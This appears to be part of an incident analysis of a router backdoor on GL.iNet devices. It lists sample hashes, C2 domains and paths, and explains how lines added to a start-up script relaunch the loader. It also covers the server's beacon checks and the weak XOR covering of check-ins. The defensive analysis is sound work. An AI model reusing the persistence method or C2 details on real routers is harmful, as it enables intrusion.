- **Build A is the set on the `adguardns` names; build B is the set on the four older names.**
  The group-2 `ujaild` is, byte for byte, the build B of the
  [second-stage page](older-backdoor-second-stage.md#the-samples).
- Each download holds one file. The ZIP records its time twice: in UTC, 8 December 2025 13:47 to
  13:49 for build A and 15 October 2025 02:16 to 02:17 for build B, and in local time, eight hours
  later (21:47 to 21:49, 10:16 to 10:17). The build number in each program, `25120821` and
  `25101510`, is the year, month, day and hour of that local time. Each set of four was packed
  within about one minute. *Corrected 1 December 2026:* these are the times each program file was last
  written, not when it was packed: `zip` stores the file's own time (tested). The four in each set
  were written 21 to 24 seconds apart, in the same order both times (finding R-62).
- The ZIP entries also record, in all eight: made on a Unix-type system (the "made by" field, 3),
  file mode 755, and the Unix owner field (`ux`, 0x7875) with user 501 and group 20. We record
  these as read and draw no conclusion from them.
- All eight hold the three hex strings and `__DAEMON_STAGE` given under "Detection" on the
  [second-stage page](older-backdoor-second-stage.md#detection), the same number of times each, so
  those marks do not depend on the name or the CPU type.
- The downloads of build B as served (encrypted), all four with
  `last-modified: Fri, 07 Nov 2025` 04:26:59 or 04:27:00 GMT: `ujaild` 2,871,712 bytes
  `db041174d4dc9fca77156e0b2bfab3ed0e4c405b32ce96f26f761296fb1dc35b`; `dropbeard` 2,933,872 bytes
  `5938fef415a90cab399985b0e9845fd8aed691026b6e13a0442141dd59cfb67f`; `nftd` 3,002,640 bytes
  `9400eabc231d5b407bee9498acb50db74b936b2dbe13596df2e4fc1504e057c6`; `mwan3rtmond` 3,041,280
  bytes `96d4111f5c33ff99d3232d7a278fc16ef9df73a62d6380d436aa286f7f53eb94`.
- Not done: none was run or disassembled. The samples are kept privately and not shared.

### Where to look on a router

The loader uses the reply's `name` for every path (section 8): it saves `/tmp/<name>`, decrypts
it to `/tmp/<name>.zip`, unpacks it, links `/usr/sbin/<name>` to `/tmp/<name>`, ends any
running `/usr/sbin/<name>` with `kill -9`, starts `/usr/sbin/<name>` and deletes both files
about a second later. On the lab router:

| What | Seen on the lab router |
|---|---|
| Second stage | command line `/usr/sbin/ujaild`, parent 1, program file `/tmp/ujaild (deleted)` |
| Loader | command line `/usr/bin/monitord /var/run/monitord.pid`, parent 1, one child `sleep 259200` |
| The loader's program file | `/usr/bin/monitord (deleted)` after a normal boot; why, below |

On a router that reports another CPU type, the same code would give `/usr/sbin/dropbeard`,
`/usr/sbin/nftd` or `/usr/sbin/mwan3rtmond`, each running from a deleted file in `/tmp`. We
have not seen these on a router. Match the names exactly: `/usr/sbin/dropbear`, without the
final `d`, is the router's own SSH server and runs on every one of the 202 routers in our second
sweep.

### Any call of the start-up script runs the backdoor

The five added lines sit at the top of `/etc/init.d/urandom_seed`, before the script's own
functions. The shell runs them whenever the script is read, whatever it was asked to do.

| What we did | What happened |
|---|---|
| A normal boot, with two lines of our own added around the five to record each run | The five lines ran **twice**. First when the service manager, procd, ran `S99urandom_seed boot` (36.5 s after boot). Then when procd ran `/etc/init.d/urandom_seed running` (38.6 s), as it does for every service it has just registered (`service_update()` in procd 2021-03-08-2cfc26f8, the version on the router; in procd since 2013). |
| One call of `/etc/init.d/urandom_seed enabled` by hand, loader running | The five lines ran: `/usr/bin/monitord` was written again. The running loader stayed. |
| The loader and its `sleep` stopped, then one call of `/etc/init.d/urandom_seed enabled` (UTC, 30 November) | 17:45:55: a new loader's beacon to `cdn.adguardns.com`, answered with a task. 17:46:06: the second stage downloaded. 17:46:09: its first check-in. 17:46:25: a new second stage running, the old one gone. |

- **Why the loader's file reads as deleted.** The second run copies the interpreter onto
  `/usr/bin/monitord` again. The router's BusyBox `cp` removes an existing file and creates a new
  one, which we showed on the router with two scratch files. So the running loader is left on
  the old, deleted file, and the file on disk is two seconds newer. This answers the open
  question in section 1. The time on `/usr/bin/monitord` is the time of the latest call of the
  script, not of the infection.
- **The order for a clean-up:**
  1. Take the five lines out of `/etc/init.d/urandom_seed`, by copying the original back from
     `/rom` or editing the file. Never by calling it.
  2. Only then stop the loader, its `sleep` and the second stage, under any of the four names.
  3. Delete `/bin/ulogd` and `/usr/bin/monitord`, and the two added lines in
     `/lib/upgrade/keep.d/netifd`.

  Stopping the processes first is not enough. The next reboot, and anything that asks the
  script a question, starts the loader again. We tested the actions `running` and `enabled`;
  we did not call `stop`, `disable` or `status`, and we have not tested whether the web
  interface or other firmware tools call the script.
- The beacon left in the same second as the call: the router had been up for about an hour, so
  the loader skipped the 300-second wait it makes when the router has been up for less than
  600 seconds (section 7).
- GL.iNet's clean-up of 24 November (finding R-40) copies the start-up script back from `/rom`
  before it stops processes, which fits this order. It stops processes named `monitord` and
  `ujaild` and deletes `/usr/sbin/ujaild` and `/tmp/ujaild`; it names none of the other three.

### What the server checks

- **A beacon gets a task only if four things match what the server holds:** the identifier,
  the router's own MAC address (`mac`), the model, and an `arch`/`endian` pair for which it has
  a file. We changed one field at a time over 18 beacons, and changing any of these four got
  HTTP 400. Changing the serial number, the DDNS name, the list of interface MAC addresses, the
  firmware version, the uptime, or the fields `firmware`, `version`, `ptsnum`, `ppid` and `errno`
  made no difference. This settles what section 13 left open. **So a beacon works only with the
  infected router's own identifier, MAC address and model together.** Whether the server keeps a
  list of them, or derives one from the others with a key of its own, is not shown.
- The task reply always has six keys, in the order `url, name, key, args, sleep, quit`: `sleep`
  259200, `quit` false, `args` empty.
- The same beacon sent ten times in seven minutes got ten tasks. A beacon with `counter` 2 or 3
  got HTTP 200 with an empty task.
- **Download tokens** are 16 letters and digits, new in every task, good for one download, and
  refused between 20 and 34 seconds after they are issued. A used, old, changed, missing or
  empty token gets HTTP 400. This settles what section 13 left open about the token refused
  after two minutes.
- The server keeps one file per CPU type: every complete download of the `aarch64` file on 29 and
  30 November had the same SHA-256.
- The three older loader names (`cdn.lede-openproject.org`, `cdn.adxinsight.com`,
  `cdn.openwrt-project.org`) accepted the same identifier and gave a task named `ujaild`, but
  serve a different file: 2,871,712 bytes, `last-modified: Fri, 07 Nov 2025 04:26:59 GMT`, the
  same from all three. Its size and date differ from build A; whether it is build B (the
  [second-stage page](older-backdoor-second-stage.md#the-samples)) we have not checked, and we
  did not keep it. *Added later on 30 November:* it is build B, byte for byte, and these names
  hold all four CPU types too (the table above).

### The second stage ran

- Its first check-in goes to `POST https://up.<domain>/v1/gl/instance` over HTTP/1.1. The client
  offers no ALPN and sends `User-Agent: Go-http-client/1.1`. The body is 276 bytes. The answer,
  48 bytes, holds an instance number and `Sleep` 43200 (12 hours).
- The same identity got the same instance number every time, over ten runs of the whole chain.
  *Added 1 December 2026:* the number is a time stamp of when the server first registered that
  identity (finding R-59). The server also registered three made-up devices we sent first check-ins
  for, so its list of instances is not a count of infected routers.
  A later check-in gets `Sleep` 43200 alone. In two days the server sent no task, no address, no
  file and no order to stop.
- **Neither stage checks the server's certificate.** The loader calls `curl -k` (section 6). The
  second stage accepted the interceptor's certificate, from an authority the lab router was never
  given.
- **The check-in is not protected by real encryption.** Its body is JSON combined with one fixed
  sequence of bytes, the same for request and reply, in two processes across a reboot and on
  both groups of servers. The server accepted a message we wrote with that sequence alone, so
  there is no key per message, no counter and no signature. Anyone on the network path can read a
  second stage's check-ins and the server's answers.
  - **How to recover the sequence:** take one check-in as the second stage holds it in memory
    (the JSON) and the same check-in as it went over the wire inside TLS, and combine them with
    XOR. The second stage does not check certificates, so a TLS interceptor on your own network
    can read the wire form. We recovered 276 bytes, the length of a first check-in; the cipher
    behind them is not identified.
  - **To compare yours with ours**, the SHA-256 of the sequence's first bytes: first 15 bytes
    (the length of an idle answer)
    `25c9ff2c5070023de62627e60c0069df715e9ffb1a753a8b67bb27f3736931bb`; first 48 bytes (a first
    answer) `34f92138dd265a6b1df77617bcf8cfeb3e2c2ffca05b326f6e738d2e93416619`; all 276 bytes
    `39da033f88a3033c0de3aea5f53f41d18ee5a672232518cd0352d78ce919057e`.
  - We do not print the bytes themselves, or the wire form of any check-in or answer, while our
    lab run continues.
- The check-in back end behind the older names (`up.adsanalypro.com`) answered the same first
  check-in with a different instance number and `Sleep` 86400.

### What we sent, and what it changed

From the lab router, under the cleaned router's identity, on 30 November: 38 requests testing
beacons, downloads and methods; 18 beacons each with one field changed; 17 beacons testing CPU
types and counter values; 3 more beacons; 15 replays of the genuine first check-in; one first check-in to the older
back end; and one check-in message of our own. Where a token came back, the download was hashed
and deleted. As a result that identity is now also registered on the older back end. The software
itself ran the whole chain ten times.

### What it does not show
- Whether the other three programs run on GL.iNet routers, and on which models.
- What the three new programs contain. *Added later on 30 November:* they hold the same marks
  (above); they were not otherwise analysed.
- Where the operator's servers are; every reply came through Cloudflare.
- What the second stage is for: in two days it received only "wait".
- Whether the operator noticed the run.

---

*Added 23 November 2026. Part of [the incident pages](../README.md). Times are UTC.*
